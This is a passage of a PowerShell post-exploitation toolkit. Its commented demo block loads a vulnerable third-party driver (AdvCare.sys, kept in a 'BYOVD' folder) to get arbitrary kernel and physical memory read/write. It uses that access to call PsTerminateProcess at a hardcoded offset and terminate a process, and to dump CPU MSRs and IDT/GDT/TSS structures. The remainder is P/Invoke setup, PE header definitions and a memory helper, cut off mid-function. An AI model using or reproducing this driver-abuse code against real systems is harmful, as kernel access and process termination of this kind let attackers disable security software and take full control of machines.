using namespace System.Management.Automation
using namespace System.Runtime.InteropServices

# Demo Code with lot of samples
<#
$psTerminate  = 7373820 # From PDB, Windows 10.0.19044.7846
$ntMod = Get-KernelModuleInfo -Handle $hFile -ModuleName 'ntoskrnl.exe'
$ntVA  = [Int64]$ntMod.ImageBase

Write-Host ("  [+] ntoskrnl.exe   : VA 0x{0:X16} (Size: 0x{1:X})" -f $ntVA, $ntMod.ImageSize)

# ---------------------------------------------------------------------------
# Driver Map using Invoke, Read, Write
# ---------------------------------------------------------------------------
 
Map-Driver `
    -handle $hFile `
    -DriverPath "D:\Software\MS Tools Pack\Post-Exploitation Tools\BYOVD\AdvCare.sys" `
    -DriverName AdvCare `
    -DeviceName AdvCare `
    -DevicePrefix Device

# ---------------------------------------------------------------------------
# Read first 8 bytes from kernel VA using Read-KernelVaToUserAlloc
# ---------------------------------------------------------------------------

$vaRead = Read-KernelVaToUserAlloc -Handle $hFile -TargetVA $ntVA -Size 8
if ($vaRead.AllocatedUserPtr -ne [IntPtr]::Zero) {
    try {
        $bytesFromVA = New-Object Byte[] 8
        [Marshal]::Copy($vaRead.AllocatedUserPtr, $bytesFromVA, 0, 8)
        $sigVA = [System.Text.Encoding]::ASCII.GetString($bytesFromVA, 0, 2)

        Write-Host ("  [+] VA Read        : Sig '{0}' | Bytes [{1}]" -f $sigVA, ($bytesFromVA -join ', '))
    } finally { }
}

# ---------------------------------------------------------------------------
# Translate kernel VA to physical address and map into user space
# ---------------------------------------------------------------------------

$paInfo = Convert-VirtualToPhysicalAddress -Handle $hFile -VirtualAddress $ntVA
if ($paInfo.PhysicalAddress -ne 0) {
    $mapRes = Map-PhysicalMemoryView `
        -Handle          $hFile `
        -PhysicalAddress ([Int64]$paInfo.PhysicalAddress) `
        -Size            4096

    Write-Host ("  [+] Map PA->UserVA : PA 0x{0:X} -> VA 0x{1:X16} | {2}" -f `
        $paInfo.PhysicalAddress, $mapRes.MappedUserAddress.ToInt64(), $mapRes.Status.NTSTATUS)

    if ($mapRes.MappedUserAddress -ne [IntPtr]::Zero) {
        try {
            $sigMap = [Marshal]::PtrToStringAnsi($mapRes.MappedUserAddress, 2)
            $magic  = [Marshal]::ReadInt16($mapRes.MappedUserAddress)

            Write-Host ("  [+] Mapped View    : Sig '{0}' | Magic 0x{1:X4}" -f $sigMap, $magic)
        }
        finally {
            # 3. Always unmap the user view when finished
            $unmapRes = Unmap-PhysicalMemoryView -Handle $hFile -MappedUserAddress $mapRes.MappedUserAddress
            Write-Host ("  [-] Unmapped View  : {0}" -f $unmapRes.Status.NTSTATUS)
        }
    }
}

# ---------------------------------------------------------------------------
# Resolve EPROCESS and invoke PsTerminateProcess on a test Notepad process
# ---------------------------------------------------------------------------

$ntBase = (Get-KernelModuleInfo -Handle $hFile -ModuleName 'ntoskrnl.exe').ImageBase
$proc   = Start-Process -FilePath Notepad -WindowStyle Normal -PassThru
$eProc  = (Get-ProcessEprocess -Handle $hFile -ProcessId $proc.Id).EprocessAddress

if ($ntBase -ne 0 -and $eProc -ne 0) {
    $funcVA  = [Int64]$ntBase + [Int64]$psTerminate
    $callRes = Invoke-KernelFunctionAtVa -Handle $hFile -FunctionVA $funcVA -Args @([Int64]$eProc, 0L)
    Write-Host ("  [+] Call VA        : Ret 0x{0:X} | {1}" -f $callRes.ReturnValue, $callRes.Status.NTSTATUS)
}

# ---------------------------------------------------------------------------
# Read Process Memory using API & PA Mapper
# ---------------------------------------------------------------------------

$testVal  = Set-IntPtr -Size 8 -InitialValue 8 -ValueType long
$va       = [Int64]$testVal.ToInt64()

# 1. Read via process memory walker
$procBytes = (Read-ProcessMemory -Handle $hFile -ProcessId $PID -TargetAddress $va -Size 8).Bytes
$vaValue   = [System.BitConverter]::ToInt64($procBytes, 0)

# 2. Translate VA -> PA and read physical memory
$paInfo    = Convert-VirtualToPhysicalAddress -Handle $hFile -VirtualAddress $va -ProcessId $PID
$paBytes   = (Read-PhysicalMemory -Handle $hFile -PhysicalAddress ([Int64]$paInfo.PhysicalAddress) -Size 8 -CacheType Cached).Bytes
$paValue   = [System.BitConverter]::ToInt64($paBytes, 0)

# 3. Walk page tables and read value from resolved PA
$ptInfo    = Resolve-PageTableWalk -Handle $hFile -VA64 $va -ProcessID $PID
$ptBytes   = (Read-PhysicalMemory -Handle $hFile -PhysicalAddress ([Int64]$ptInfo.PhysicalAddress) -Size 8 -CacheType Cached).Bytes
$ptValue   = [System.BitConverter]::ToInt64($ptBytes, 0)

Write-Host ("  [+] Read VA / PA   : VA 0x{0:X16} = {1} | PA 0x{2:X} = {3}" -f $va, $vaValue, $paInfo.PhysicalAddress, $paValue)
Write-Host ("  [+] Page Walk      : CR3 0x{0:X} | Page {1} | PA 0x{2:X} = {3}" -f $ptInfo.CR3, $ptInfo.PageSize, $ptInfo.PhysicalAddress, $ptValue)
Write-Host

# ---------------------------------------------------------------------------
# Cpu Msr Test
# ---------------------------------------------------------------------------

function Fmt($val) { '0x' + ([Int64]$val).ToString('X16') }

# Vendor String (leaf 0)
$leaf0 = Invoke-Cpuid -Handle $hFile -FunctionId 0
$maxLeaf = $leaf0.EAX

$vendorBytes = [byte[]]::new(12)
[BitConverter]::GetBytes([Int32]$leaf0.EBX).CopyTo($vendorBytes, 0)
[BitConverter]::GetBytes([Int32]$leaf0.EDX).CopyTo($vendorBytes, 4)
[BitConverter]::GetBytes([Int32]$leaf0.ECX).CopyTo($vendorBytes, 8)
$vendor = [Text.Encoding]::ASCII.GetString($vendorBytes)

# Brand String (leaves 0x80000002..0x80000004)
$brandBytes = [byte[]]::new(48)
for ($i = 0; $i -lt 3; $i++) {
    $leaf = Invoke-Cpuid -Handle $hFile -FunctionId (0x80000002 + $i)
    [BitConverter]::GetBytes([Int32]$leaf.EAX).CopyTo($brandBytes, $i * 16 + 0)
    [BitConverter]::GetBytes([Int32]$leaf.EBX).CopyTo($brandBytes, $i * 16 + 4)
    [BitConverter]::GetBytes([Int32]$leaf.ECX).CopyTo($brandBytes, $i * 16 + 8)
    [BitConverter]::GetBytes([Int32]$leaf.EDX).CopyTo($brandBytes, $i * 16 + 12)
}
$brand = [Text.Encoding]::ASCII.GetString($brandBytes).Trim("`0").Trim()

# Signature (leaf 1) — Family / Model / Stepping
$leaf1   = Invoke-Cpuid -Handle $hFile -FunctionId 1
$eax     = [Int32]$leaf1.EAX
$stepping = $eax -band 0xF
$baseModel  = ($eax -shr 4) -band 0xF
$baseFamily = ($eax -shr 8) -band 0xF
$extModel   = ($eax -shr 16) -band 0xF
$extFamily  = ($eax -shr 20) -band 0xFF

$family = if ($baseFamily -eq 0xF) { $baseFamily + $extFamily } else { $baseFamily }
$model  = if ($baseFamily -in @(0x6, 0xF)) { ($extModel -shl 4) + $baseModel } else { $baseModel }

# Feature Flags (leaf 1)
$edx = [Int32]$leaf1.EDX
$ecx = [Int32]$leaf1.ECX
$features = @()
if ($edx -band (1 -shl 25)) { $features += 'SSE' }
if ($edx -band (1 -shl 26)) { $features += 'SSE2' }
if ($ecx -band (1 -shl  0)) { $features += 'SSE3' }
if ($ecx -band (1 -shl  9)) { $features += 'SSSE3' }
if ($ecx -band (1 -shl 19)) { $features += 'SSE4.1' }
if ($ecx -band (1 -shl 20)) { $features += 'SSE4.2' }
if ($ecx -band (1 -shl 28)) { $features += 'AVX' }
if ($ecx -band (1 -shl 25)) { $features += 'AES-NI' }
if ($ecx -band (1 -shl  5)) { $features += 'VMX' }
if ($edx -band (1 -shl  4)) { $features += 'TSC' }
if ($edx -band (1 -shl 23)) { $features += 'MMX' }

# Extended Features (leaf 7, sub-leaf 0)
$leaf7 = Invoke-Cpuid -Handle $hFile -FunctionId 7 -SubFunctionId 0
$ebx7  = [Int32]$leaf7.EBX
if ($ebx7 -band (1 -shl  5)) { $features += 'AVX2' }
if ($ebx7 -band (1 -shl 16)) { $features += 'AVX-512F' }

# Core / Thread Count (leaf 1)
$logicalPerPkg = ($leaf1.EBX -shr 16) -band 0xFF


# Print
Write-Host
Write-Host "  [+] CPU Vendor     : $vendor"
Write-Host "  [+] CPU Brand      : $brand"
Write-Host "  [+] Family/Model   : Family $family, Model $model, Stepping $stepping"
Write-Host "  [+] Max CPUID Leaf : 0x$($maxLeaf.ToString('X'))"
Write-Host "  [+] Logical CPUs   : $logicalPerPkg (per package)"
Write-Host "  [+] Features       : $($features -join ', ')"
Write-Host

Write-Host "`n=== CPU System Table MSRs ===" -ForegroundColor Cyan

$lstar = Read-CpuMsr -Handle $hFile -MsrIndex 0xC0000082
Write-Host "[+] LSTAR (SYSCALL RIP)    : $(Fmt $lstar.Value)"

$star  = Read-CpuMsr -Handle $hFile -MsrIndex 0xC0000081
Write-Host "[+] STAR  (SYSCALL CS/SS)  : $(Fmt $star.Value)"

$cstar = Read-CpuMsr -Handle $hFile -MsrIndex 0xC0000083
Write-Host "[+] CSTAR (SYSCALL32 RIP)  : $(Fmt $cstar.Value)"

$sfmask = Read-CpuMsr -Handle $hFile -MsrIndex 0xC0000084
Write-Host "[+] FMASK (SYSCALL RFLAGS) : $(Fmt $sfmask.Value)"

$gsBase  = Read-CpuMsr -Handle $hFile -MsrIndex 0xC0000101
Write-Host "`n[+] GS_BASE (kernel KPCR)  : $(Fmt $gsBase.Value)"

$kgsBase = Read-CpuMsr -Handle $hFile -MsrIndex 0xC0000102
Write-Host "[+] KERNEL_GS_BASE (swap)  : $(Fmt $kgsBase.Value)"

$fsBase  = Read-CpuMsr -Handle $hFile -MsrIndex 0xC0000100
Write-Host "[+] FS_BASE                : $(Fmt $fsBase.Value)"

$sysCs  = Read-CpuMsr -Handle $hFile -MsrIndex 0x174
$sysEsp = Read-CpuMsr -Handle $hFile -MsrIndex 0x175
$sysEip = Read-CpuMsr -Handle $hFile -MsrIndex 0x176
Write-Host "`n[+] SYSENTER_CS            : $(Fmt $sysCs.Value)"
Write-Host "[+] SYSENTER_ESP           : $(Fmt $sysEsp.Value)"
Write-Host "[+] SYSENTER_EIP           : $(Fmt $sysEip.Value)"

$efer = Read-CpuMsr -Handle $hFile -MsrIndex 0xC0000080
Write-Host "`n[+] EFER                   : $(Fmt $efer.Value)"
Write-Host "    SYSCALL (SCE)          : $($efer.Value -band 1)"
Write-Host "    Long Mode (LME)        : $(($efer.Value -shr 8) -band 1)"
Write-Host "    Long Mode Active       : $(($efer.Value -shr 10) -band 1)"
Write-Host "    NX Enable              : $(($efer.Value -shr 11) -band 1)"

# 1. Get KPCR from GS_BASE
$gs = Read-CpuMsr -Handle $hFile -MsrIndex 0xC0000101
Write-Host "[+] KPCR (GS_BASE): $(Fmt $gs.Value)"

# 2. Read IdtBase from KPCR+0x38
$idtResult = Read-KernelVaToUserAlloc -Handle $hFile -TargetVA ([IntPtr]::Add($gs.Value, 0x38)) -Size 8
$idtBase = [Int64][Marshal]::ReadInt64($idtResult.AllocatedUserPtr, 0)
Write-Host "[+] IDT Base      : $(Fmt $idtBase)`n"

# 3. Also read GDT and TSS while we're here
$gdtResult = Read-KernelVaToUserAlloc -Handle $hFile -TargetVA ([IntPtr]::Add($gs.Value, 0x40)) -Size 8
$gdtBase = [Int64][Marshal]::ReadInt64($gdtResult.AllocatedUserPtr, 0)
Write-Host "[+] GDT Base      : $(Fmt $gdtBase)"

$tssResult = Read-KernelVaToUserAlloc -Handle $hFile -TargetVA ([IntPtr]::Add($gs.Value, 0x48)) -Size 8
$tssBase = [Int64][Marshal]::ReadInt64($tssResult.AllocatedUserPtr, 0)
Write-Host "[+] TSS Base      : $(Fmt $tssBase)`n"

# 4. Parse IDT entries (each = 16 bytes)
$names = @{
    0x00 = '#DE Divide Error'
    0x01 = '#DB Debug'
    0x02 = 'NMI'
    0x03 = '#BP Breakpoint'
    0x04 = '#OF Overflow'
    0x05 = '#BR Bound Range'
    0x06 = '#UD Invalid Opcode'
    0x07 = '#NM Device N/A'
    0x08 = '#DF Double Fault'
    0x0A = '#TS Invalid TSS'
    0x0B = '#NP Segment Not Present'
    0x0C = '#SS Stack Fault'
    0x0D = '#GP General Protection'
    0x0E = '#PF Page Fault'
    0x12 = '#MC Machine Check'
    0x2C = 'Assertion'
    0x2F = 'Spurious Int'
}

# Read first 48 IDT entries (48 * 16 = 768 bytes)
$count = 48
$idtData = Read-KernelVaToUserAlloc -Handle $hFile -TargetVA $idtBase -Size ($count * 16)

Write-Host "=== IDT Entries ===" -ForegroundColor Cyan
Write-Host ("{0,-6} {1,-28} {2,-20} {3}" -f "Vec", "Name", "Handler", "IST")
Write-Host ("-" * 70)

for ($i = 0; $i -lt $count; $i++) {
    $off = $i * 16
    $lo   = [Int32][Marshal]::ReadInt16($idtData.AllocatedUserPtr, $off) -band 0xFFFF
    $sel  = [Int32][Marshal]::ReadInt16($idtData.AllocatedUserPtr, $off + 2) -band 0xFFFF
    $ist  = [Marshal]::ReadByte($idtData.AllocatedUserPtr, $off + 4) -band 0x7
    $mid  = [Int32][Marshal]::ReadInt16($idtData.AllocatedUserPtr, $off + 6) -band 0xFFFF
    $hi   = [Int64][Int32][Marshal]::ReadInt32($idtData.AllocatedUserPtr, $off + 8)

    $handler = ($hi -shl 32) -bor ($mid -shl 16) -bor $lo

    $name = if ($names.ContainsKey($i)) { $names[$i] } else { "-" }

    if ($handler -ne 0) {
        $istStr = if ($ist -gt 0) { "IST$ist" } else { "-" }
        Write-Host ("{0,-6} {1,-28} {2,-20} {3}" -f "0x$($i.ToString('X2'))", $name, (Fmt $handler), $istStr)
    }
}

foreach ($ptr in @($idtResult, $gdtResult, $tssResult, $idtData)) {
    if ($ptr -and $ptr.AllocatedUserPtr -ne [IntPtr]::Zero) {
        Release-IntPtr $ptr.AllocatedUserPtr -Method NtHandle
    }
}
#>

#region Init
try {
    $Module = [AppDomain]::CurrentDomain.GetAssemblies() | ? { $_.ManifestModule.ScopeName -eq "KHApi" } | select -Last 1
    $KHNtApi = $Module.GetTypes()[0]
}
catch {
    $Module = [AppDomain]::CurrentDomain.DefineDynamicAssembly("null", 1).DefineDynamicModule("KHApi", $False).DefineType("null")
    @(
        @('null', 'null', [int], @()),  # Dummy, force an array
        @('EnumDeviceDrivers',          'psapi.dll',    [bool],  @([IntPtr], [UInt32], [UInt32].MakeByRefType())),
        @('NtCreateFile',               'ntdll.dll',    [int32], @([IntPtr].MakeByRefType(), [int32], [IntPtr], [IntPtr], [IntPtr], [int32], [int32], [int32], [int32], [IntPtr], [int32])),
        @('DeviceIoControl',            'kernel32.dll', [bool],  @([IntPtr], [UInt32], [IntPtr], [UInt32], [IntPtr], [UInt32], [UInt32].MakeByRefType(), [IntPtr])),
        @('NtDeviceIoControlFile',      'ntdll.dll',    [int32], @([IntPtr], [IntPtr], [IntPtr], [IntPtr], [IntPtr], [UInt32], [IntPtr], [UInt32], [IntPtr], [UInt32])),
        @('NtWaitForSingleObject',      'ntdll.dll',    [int32], @([IntPtr], [bool], [IntPtr])),
        @('RtlQueryModuleInformation',  'ntdll.dll',    [int32], @([UInt32].MakeByRefType(), [UInt32], [IntPtr])),
        @('NtClose',                    'ntdll.dll',    [int32], @([IntPtr])),
        @('CloseHandle',                'kernel32.dll', [bool],  @([IntPtr])),
        @('SymInitialize',              'dbghelp.dll', [bool],   @([IntPtr], [string], [bool])),
        @('SymCleanup',                 'dbghelp.dll', [bool],   @([IntPtr])),
        @('SymLoadModuleEx',            'dbghelp.dll', [UInt64], @([IntPtr], [IntPtr], [string], [string], [UInt64], [UInt32], [IntPtr], [UInt32])),
        @('SymFromName',                'dbghelp.dll', [bool],   @([IntPtr], [string], [IntPtr]))
    ) | % {
        $Module.DefinePInvokeMethod(($_[0]), ($_[1]), 22, 1, [Type]($_[2]), [Type[]]($_[3]), 1, 3).SetImplementationFlags(128)
    }
    $KHNtApi = $Module.CreateType()
}
if (!([PSTypeName]'PE').Type) {
$code = @"
using System;
using System.Runtime.InteropServices;

public class PE
{
    [Flags]
    public enum IMAGE_DOS_SIGNATURE : ushort
    {
        DOS_SIGNATURE = 0x5A4D,
        OS2_SIGNATURE = 0x454E,
        OS2_SIGNATURE_LE = 0x454C,
        VXD_SIGNATURE = 0x454C
    }

    [Flags]
    public enum IMAGE_NT_SIGNATURE : uint
    {
        VALID_PE_SIGNATURE = 0x00004550
    }

    [Flags]
    public enum IMAGE_FILE_MACHINE : ushort
    {
        UNKNOWN = 0x0000,
        I386 = 0x014C,
        AMD64 = 0x8664,
        ARM = 0x01C0,
        ARM64 = 0xAA64
    }

    [Flags]
    public enum IMAGE_FILE_CHARACTERISTICS : ushort
    {
        RELOCS_STRIPPED = 0x0001,
        EXECUTABLE_IMAGE = 0x0002,
        LINE_NUMS_STRIPPED = 0x0004,
        LOCAL_SYMS_STRIPPED = 0x0008,
        AGGRESIVE_WS_TRIM = 0x0010,
        LARGE_ADDRESS_AWARE = 0x0020,
        BYTES_REVERSED_LO = 0x0080,
        BIT32_MACHINE = 0x0100,
        DEBUG_STRIPPED = 0x0200,
        REMOVABLE_RUN_FROM_SWAP = 0x0400,
        NET_RUN_FROM_SWAP = 0x0800,
        SYSTEM = 0x1000,
        DLL = 0x2000,
        UP_SYSTEM_ONLY = 0x4000,
        BYTES_REVERSED_HI = 0x8000
    }

    [Flags]
    public enum IMAGE_NT_OPTIONAL_HDR_MAGIC : ushort
    {
        PE32 = 0x10B,
        PE64 = 0x20B
    }

    [Flags]
    public enum IMAGE_SUBSYSTEM : ushort
    {
        UNKNOWN = 0,
        NATIVE = 1,
        WINDOWS_GUI = 2,
        WINDOWS_CUI = 3,
        POSIX_CUI = 7,
        WINDOWS_CE_GUI = 9,
        EFI_APPLICATION = 10,
        EFI_BOOT_SERVICE_DRIVER = 11,
        EFI_RUNTIME_DRIVER = 12,
        EFI_ROM = 13,
        XBOX = 14
    }

    [Flags]
    public enum IMAGE_DLLCHARACTERISTICS : ushort
    {
        HIGH_ENTROPY_VA = 0x0020,
        DYNAMIC_BASE = 0x0040,
        FORCE_INTEGRITY = 0x0080,
        NX_COMPAT = 0x0100,
        NO_ISOLATION = 0x0200,
        NO_SEH = 0x0400,
        NO_BIND = 0x0800,
        APPCONTAINER = 0x1000,
        WDM_DRIVER = 0x2000,
        GUARD_CF = 0x4000,
        TERMINAL_SERVER_AWARE = 0x8000
    }

    [Flags]
    public enum IMAGE_SCN : uint
    {
        TYPE_NO_PAD = 0x00000008,
        CNT_CODE = 0x00000020,
        CNT_INITIALIZED_DATA = 0x00000040,
        CNT_UNINITIALIZED_DATA = 0x00000080,
        LNK_OTHER = 0x00000100,
        LNK_INFO = 0x00000200,
        LNK_REMOVE = 0x00000800,
        LNK_COMDAT = 0x00001000,
        GPREL = 0x00008000,
        MEM_16BIT = 0x00020000,
        MEM_LOCKED = 0x00040000,
        MEM_PRELOAD = 0x00080000,
        LNK_NRELOC_OVFL = 0x01000000,
        MEM_DISCARDABLE = 0x02000000,
        MEM_NOT_CACHED = 0x04000000,
        MEM_NOT_PAGED = 0x08000000,
        MEM_SHARED = 0x10000000,
        MEM_EXECUTE = 0x20000000,
        MEM_READ = 0x40000000,
        MEM_WRITE = 0x80000000
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_DOS_HEADER
    {
        public IMAGE_DOS_SIGNATURE e_magic;
        public ushort e_cblp;
        public ushort e_cp;
        public ushort e_crlc;
        public ushort e_cparhdr;
        public ushort e_minalloc;
        public ushort e_maxalloc;
        public ushort e_ss;
        public ushort e_sp;
        public ushort e_csum;
        public ushort e_ip;
        public ushort e_cs;
        public ushort e_lfarlc;
        public ushort e_ovno;
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst = 8)]
        public string e_res;
        public ushort e_oemid;
        public ushort e_oeminfo;
        [MarshalAsAttribute(UnmanagedType.ByValArray, SizeConst=10)]
        public ushort[] e_res2;
        public int e_lfanew;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_FILE_HEADER
    {
        public IMAGE_FILE_MACHINE Machine;
        public ushort NumberOfSections;
        public uint TimeDateStamp;
        public uint PointerToSymbolTable;
        public uint NumberOfSymbols;
        public ushort SizeOfOptionalHeader;
        public IMAGE_FILE_CHARACTERISTICS Characteristics;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_NT_HEADERS32
    {
        public IMAGE_NT_SIGNATURE Signature;
        public _IMAGE_FILE_HEADER FileHeader;
        public _IMAGE_OPTIONAL_HEADER32 OptionalHeader;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_NT_HEADERS64
    {
        public IMAGE_NT_SIGNATURE Signature;
        public _IMAGE_FILE_HEADER FileHeader;
        public _IMAGE_OPTIONAL_HEADER64 OptionalHeader;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_OPTIONAL_HEADER32
    {
        public IMAGE_NT_OPTIONAL_HDR_MAGIC Magic;
        public byte MajorLinkerVersion;
        public byte MinorLinkerVersion;
        public uint SizeOfCode;
        public uint SizeOfInitializedData;
        public uint SizeOfUninitializedData;
        public uint AddressOfEntryPoint;
        public uint BaseOfCode;
        public uint BaseOfData;
        public uint ImageBase;
        public uint SectionAlignment;
        public uint FileAlignment;
        public ushort MajorOperatingSystemVersion;
        public ushort MinorOperatingSystemVersion;
        public ushort MajorImageVersion;
        public ushort MinorImageVersion;
        public ushort MajorSubsystemVersion;
        public ushort MinorSubsystemVersion;
        public uint Win32VersionValue;
        public uint SizeOfImage;
        public uint SizeOfHeaders;
        public uint CheckSum;
        public IMAGE_SUBSYSTEM Subsystem;
        public IMAGE_DLLCHARACTERISTICS DllCharacteristics;
        public uint SizeOfStackReserve;
        public uint SizeOfStackCommit;
        public uint SizeOfHeapReserve;
        public uint SizeOfHeapCommit;
        public uint LoaderFlags;
        public uint NumberOfRvaAndSizes;
        [MarshalAsAttribute(UnmanagedType.ByValArray, SizeConst=16)]
        public _IMAGE_DATA_DIRECTORY[] DataDirectory;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_OPTIONAL_HEADER64
    {
        public IMAGE_NT_OPTIONAL_HDR_MAGIC Magic;
        public byte MajorLinkerVersion;
        public byte MinorLinkerVersion;
        public uint SizeOfCode;
        public uint SizeOfInitializedData;
        public uint SizeOfUninitializedData;
        public uint AddressOfEntryPoint;
        public uint BaseOfCode;
        public ulong ImageBase;
        public uint SectionAlignment;
        public uint FileAlignment;
        public ushort MajorOperatingSystemVersion;
        public ushort MinorOperatingSystemVersion;
        public ushort MajorImageVersion;
        public ushort MinorImageVersion;
        public ushort MajorSubsystemVersion;
        public ushort MinorSubsystemVersion;
        public uint Win32VersionValue;
        public uint SizeOfImage;
        public uint SizeOfHeaders;
        public uint CheckSum;
        public IMAGE_SUBSYSTEM Subsystem;
        public IMAGE_DLLCHARACTERISTICS DllCharacteristics;
        public ulong SizeOfStackReserve;
        public ulong SizeOfStackCommit;
        public ulong SizeOfHeapReserve;
        public ulong SizeOfHeapCommit;
        public uint LoaderFlags;
        public uint NumberOfRvaAndSizes;
        [MarshalAsAttribute(UnmanagedType.ByValArray, SizeConst=16)]
        public _IMAGE_DATA_DIRECTORY[] DataDirectory;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_DATA_DIRECTORY
    {
        public uint VirtualAddress;
        public uint Size;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_EXPORT_DIRECTORY
    {
        public uint Characteristics;
        public uint TimeDateStamp;
        public ushort MajorVersion;
        public ushort MinorVersion;
        public uint Name;
        public uint Base;
        public uint NumberOfFunctions;
        public uint NumberOfNames;
        public uint AddressOfFunctions;
        public uint AddressOfNames;
        public uint AddressOfNameOrdinals;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_SECTION_HEADER
    {
        [MarshalAs(UnmanagedType.ByValTStr, SizeConst = 8)]
        public string Name;
        public uint VirtualSize;
        public uint VirtualAddress;
        public uint SizeOfRawData;
        public uint PointerToRawData;
        public uint PointerToRelocations;
        public uint PointerToLinenumbers;
        public ushort NumberOfRelocations;
        public ushort NumberOfLinenumbers;
        public IMAGE_SCN Characteristics;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_IMPORT_DESCRIPTOR
    {
        public uint OriginalFirstThunk;
        public uint TimeDateStamp;
        public uint ForwarderChain;
        public uint Name;
        public uint FirstThunk;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_THUNK_DATA32
    {
        public Int32 AddressOfData;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_THUNK_DATA64
    {
        public Int64 AddressOfData;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_IMPORT_BY_NAME
    {
        public ushort Hint;
        public char Name;
    }

    [StructLayout(LayoutKind.Sequential, Pack=1)]
    public struct _IMAGE_DEBUG_DIRECTORY
    {
        public uint Characteristics;
        public uint TimeDateStamp;
        public ushort MajorVersion;
        public ushort MinorVersion;
        public uint Type;
        public uint SizeOfData;
        public uint AddressOfRawData;
        public uint PointerToRawData;
    }
}
"@
$compileParams = New-Object System.CodeDom.Compiler.CompilerParameters
$compileParams.ReferencedAssemblies.AddRange(@('System.dll', 'mscorlib.dll'))
$compileParams.GenerateInMemory = $True
Add-Type -TypeDefinition $code -CompilerParameters $compileParams -PassThru -WarningAction SilentlyContinue | Out-Null
}
function Set-IntPtr {
    [CmdletBinding(DefaultParameterSetName = 'BySize')]
    param(
        [Parameter(Mandatory = $true, ParameterSetName = 'BySize')]
        [Parameter(Mandatory = $true, ParameterSetName = 'FromCustomObjectList')]
        [int]$Size,

        [Parameter(Mandatory = $false, ParameterSetName = 'BySize')]
        [long]$InitialValue = 0,

        [Parameter(Mandatory = $false, ParameterSetName = 'BySize')]
        [ValidateSet('byte', 'short', 'int', 'long')]
        [string]$ValueType = 'int',

        [Parameter(Mandatory = $false, ParameterSetName = 'BySize')]
        [switch]$WriteSizeAtZero,

        [Parameter(Mandatory = $true, ParameterSetName = 'ByData')]
        [Alias('FromArray')]
        [byte[]]$Data,

        [Parameter(Mandatory = $true, ParameterSetName = 'ByObject')]
        [Alias('FromObject')]
        [object]$Object,

        [Parameter(Mandatory = $true, ParameterSetName = 'FromCustomObjectList')]
        [object[]]$TypeSize,

        [Parameter(Mandatory = $true, ParameterSetName = 'FromCustomObjectList')]
        [object[]]$Values,

        [Parameter(Mandatory = $true, ParameterSetName = 'Release')]
        [Parameter(Mandatory = $true, ParameterSetName = 'MakeRefType')]
        [Alias('FromHandle')]
        [IntPtr]$hHandle,

        [Parameter(Mandatory = $true, ParameterSetName = 'MakeRefType')]
        [switch]$MakeRefType,

        [Parameter(Mandatory = $true, ParameterSetName = 'Release')]
        [switch]$Release,

        [Parameter(Mandatory = $false, ParameterSetName = 'BySize')]
        [Parameter(Mandatory = $false, ParameterSetName = 'ByObject')]
        [switch]$UsePointerSize
    )

    switch ($PsCmdlet.ParameterSetName) {

        'FromCustomObjectList' {
            if ($TypeSize.Count -ne $Values.Count) {
                throw [System.ArgumentException]::new("The number of items in -TypeSize ($($TypeSize.Count)) must match the number of items in -Values ($($Values.Count)).")
            }

            $byteSizes = foreach ($element in $TypeSize) {
                if ($element -is [type]) {
                    [Marshal]::SizeOf([Type]$element)
                } else {
                    [int]$element
                }
            }

            $TotalSize = 0
            foreach ($s in $byteSizes) { $TotalSize += $s }
            if ($Size -gt $TotalSize) { $TotalSize = $Size }

            $AlignedSize = ($TotalSize + 7) -band (-8)
            $ptr = [Marshal]::AllocHGlobal($AlignedSize)
            0..(($AlignedSize / 8) - 1) | % { [Marshal]::WriteInt64($ptr, ($_ * 8), 0L) }

            $currentOffset = 0
            for ($i = 0; $i -lt $Values.Count; $i++) {
                $size  = $byteSizes[$i]
                $value = $Values[$i]
                switch ($size) {
                    1 { [Marshal]::WriteByte($ptr, $currentOffset, [byte]$value) }
                    2 { [Marshal]::WriteInt16($ptr, $currentOffset, [int16]$value) }
                    4 { [Marshal]::WriteInt32($ptr, $currentOffset, [int32]$value) }
                    8 { [Marshal]::WriteInt64($ptr, $currentOffset, [int64]$value) }
                    Default {
                        [Marshal]::FreeHGlobal($ptr)
                        throw [System.ArgumentException]::new("Unsupported size element '$size'. Only 1, 2, 4, 8 are supported.")
                    }
                }
                $currentOffset += $size
            }
            return $ptr
        }

        'MakeRefType' {
            $handlePtr = [Marshal]::AllocHGlobal([IntPtr]::Size)
            [Marshal]::WriteIntPtr($handlePtr, 0, $hHandle)
            return $handlePtr
        }

        'Release' {
            if ($hHandle -and $hHandle -ne [IntPtr]::Zero) {
                [Marshal]::FreeHGlobal($hHandle)
            }
            return
        }

        'ByData' {
            $Size = $Data.Length
            $ptr = [Marshal]::AllocHGlobal($Size)
            [Marshal]::Copy($Data, 0, $ptr, $Size)
            return $ptr
        }

        Default {
            if ($PsCmdlet.ParameterSetName -eq 'ByObject') {
                $Size = [Marshal]::SizeOf($Object)
            }

            if ($Size -le 0) {
                throw [System.ArgumentException]::new("Size must be a positive non-zero integer.")
            }

            $AlignedSize = ($Size + 7) -band (-8)
            $ptr = [Marshal]::AllocHGlobal($AlignedSize)
            0..(($AlignedSize / 8) - 1) | % { [Marshal]::WriteInt64($ptr, ($_ * 8), 0L) }

            if ($PSBoundParameters.ContainsKey('Object')) {
                [Marshal]::StructureToPtr($Object, $ptr, $false)
            }
            elseif ($WriteSizeAtZero) {
                $requiredSize = if ($UsePointerSize) { [IntPtr]::Size } else { 4 }
                if ($Size -lt $requiredSize) {
                    [Marshal]::FreeHGlobal($ptr)
                    throw [System.ArgumentException]::new("Cannot write header size. Buffer ($Size bytes) < required ($requiredSize bytes).")
